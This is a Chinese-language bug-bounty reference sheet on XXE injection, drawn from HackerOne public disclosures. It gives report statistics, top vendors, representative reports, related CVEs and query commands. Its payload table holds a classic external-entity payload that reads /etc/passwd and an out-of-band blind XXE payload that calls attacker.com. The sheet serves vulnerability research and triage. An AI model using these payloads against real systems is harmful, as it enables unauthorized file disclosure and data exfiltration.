# XXE注入 · HexBrain 实战情报

> 数据来源：HexBrain 本地库 `hexbrain.db`（HackerOne 公开披露快照，共 15,236 条报告、$5,039,453 赏金、1,811 条 CVE 中 1,781 条带 CISA KEV 标记）。
> 统计口径、已知脏字段与免责说明见合集根目录 [README.md](../README.md)；引用任何数字前请先用 `query_hexbrain.py` 复核。

## 同类报告规模

| 指标 | 数值 | 口径 |
|---|---|---|
| 同类公开报告 | 66 条 | 弱点字段或标题命中本技能关键词 |
| 累计赏金 | $17,600 | 同上 |
| 有赏金报告占比 | 16.7%（11 条） | 同上 |
| 单条平均赏金 | $1,600 | 仅计有赏金样本 |
| 涉及厂商 | 34 家 | 同上 |
| 上位类别报告 | 1,503 条 | INJ（193） + RCE（1,310），类别口径，仅供横向对比 |

## 弱点分布（CWE 对齐，按报告数）

| # | 类别 | 弱点 | 报告数 | 累计赏金 |
|---|---|---|---|---|
| 1 | INJ | XML External Entities (XXE) | 43 | $14,600 |

## 高产出厂商（同类报告数 Top）

| # | 厂商 | 报告数 | 累计赏金 |
|---|---|---|---|
| 1 | Mail.ru | 9 | $8,800 |
| 2 | Informatica | 8 | — |
| 3 | U.S. Dept Of Defense | 7 | — |
| 4 | QIWI | 3 | — |
| 5 | h1-5411-CTF | 3 | — |
| 6 | Central Security Project | 2 | — |
| 7 | DuckDuckGo | 2 | — |
| 8 | GitHub Security Lab | 2 | $1,800 |

## 代表案例（同类，按赏金 Top）

| # | 报告 | 厂商 | 严重度 | 赏金 | 票数 | 标题 |
|---|---|---|---|---|---|---|
| 1 | [505947](https://hackerone.com/reports/505947) | Mail.ru | 严重 | $6,000 | 264 | XXE on pulse.mail.ru |
| 2 | [72272](https://hackerone.com/reports/72272) | Pornhub | 高 | $2,500 | 138 | Multiple endpoints are vulnerable to XML External Entity injection (XXE) |
| 3 | [334488](https://hackerone.com/reports/334488) | Open-Xchange | 高 | $2,000 | 86 | Blind XXE via Powerpoint files |
| 4 | [1512937](https://hackerone.com/reports/1512937) | GitHub Security Lab | 高 | $1,800 | 4 | [Python]: CWE-611: XXE |
| 5 | [347139](https://hackerone.com/reports/347139) | Rockstar Games | 高 | $1,500 | 79 | LFI and SSRF via XXE in emblem editor |
| 6 | [277341](https://hackerone.com/reports/277341) | Mail.ru | 中 | $1,000 | 12 | blind XXE when uploading avatar in mymail phone app |
| 7 | [276276](https://hackerone.com/reports/276276) | Mail.ru | 中 | $800 | 23 | Blind XXE on my.mail.ru |
| 8 | [154096](https://hackerone.com/reports/154096) | Uber | 中 | $500 | 56 | Blind OOB XXE At "http://ubermovement.com/" |
| 9 | [296622](https://hackerone.com/reports/296622) | VK.com | 中 | $500 | 18 | Blind XXE on pu.vk.com |
| 10 | [690387](https://hackerone.com/reports/690387) | Mail.ru | 中 | $500 | 12 | OOB XXE |

## 常见 payload 形态

| 分类 | 名称 | payload |
|---|---|---|
| XXE | Classic External Entity File Read | `<?xml version="1.0"?><!DOCTYPE root [<!ENTITY test SYSTEM "file:///etc/passwd">]><root>&test;</root>` |
| XXE | Out-Of-Band Blind XXE via Parameter Entity | `<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://attacker.com/eval.dtd"> %xxe;]>` |

## 关联 CVE（含 CISA KEV 在野利用标记）

| CVE | 产品 | 标题 | KEV | EPSS |
|---|---|---|---|---|
| [CVE-2016-9563](https://nvd.nist.gov/vuln/detail/CVE-2016-9563) | NetWeaver | SAP NetWeaver XML External Entity (XXE) Vulnerability | 是 | — |
| [CVE-2019-13608](https://nvd.nist.gov/vuln/detail/CVE-2019-13608) | StoreFront Server | Citrix StoreFront Server XML External Entity (XXE) Processing Vulnerability | 是 | — |
| [CVE-2019-9670](https://nvd.nist.gov/vuln/detail/CVE-2019-9670) | Zimbra Collaboration Suite (ZCS) | Synacor Zimbra Collaboration Suite (ZCS) Improper Restriction of XML External En | 是 | — |
| [CVE-2023-45727](https://nvd.nist.gov/vuln/detail/CVE-2023-45727) | Proself | North Grid Proself Improper Restriction of XML External Entity (XXE) Reference V | 是 | — |
| [CVE-2024-34102](https://nvd.nist.gov/vuln/detail/CVE-2024-34102) | Commerce and Magento Open Source | Adobe Commerce and Magento Open Source Improper Restriction of XML External Enti | 是 | — |
| [CVE-2025-2775](https://nvd.nist.gov/vuln/detail/CVE-2025-2775) | SysAid On-Prem | SysAid On-Prem Improper Restriction of XML External Entity Reference Vulnerabili | 是 | — |
| [CVE-2025-2776](https://nvd.nist.gov/vuln/detail/CVE-2025-2776) | SysAid On-Prem | SysAid On-Prem Improper Restriction of XML External Entity Reference Vulnerabili | 是 | — |
| [CVE-2025-58360](https://nvd.nist.gov/vuln/detail/CVE-2025-58360) | GeoServer | OSGeo GeoServer Improper Restriction of XML External Entity Reference Vulnerabil | 是 | — |
| [CVE-2026-20320](https://nvd.nist.gov/vuln/detail/CVE-2026-20320) | BroadWorks | Cisco BroadWorks Improper Restriction of XML External Entity Reference Vulnerabi | 是 | — |

## 使用边界与复跑方式

- 这些是**已披露、已被厂商收单**的公开案例，用于选点、构造验证思路与判断厂商在意什么，不能推断目标一定存在同类问题。

- 赏金高低反映厂商定价与资产位置（主站 vs 边缘资产），**不等于严重度**；把「高赏金」直接写成「高危」是常见的报告退单原因。

- 复跑与下钻：

```bash

python query_hexbrain.py class INJ --limit 20

python query_hexbrain.py weakness "xml external" --limit 20

python query_hexbrain.py cve "XML External Entity" --limit 20

python query_hexbrain.py skill 10 --limit 20

```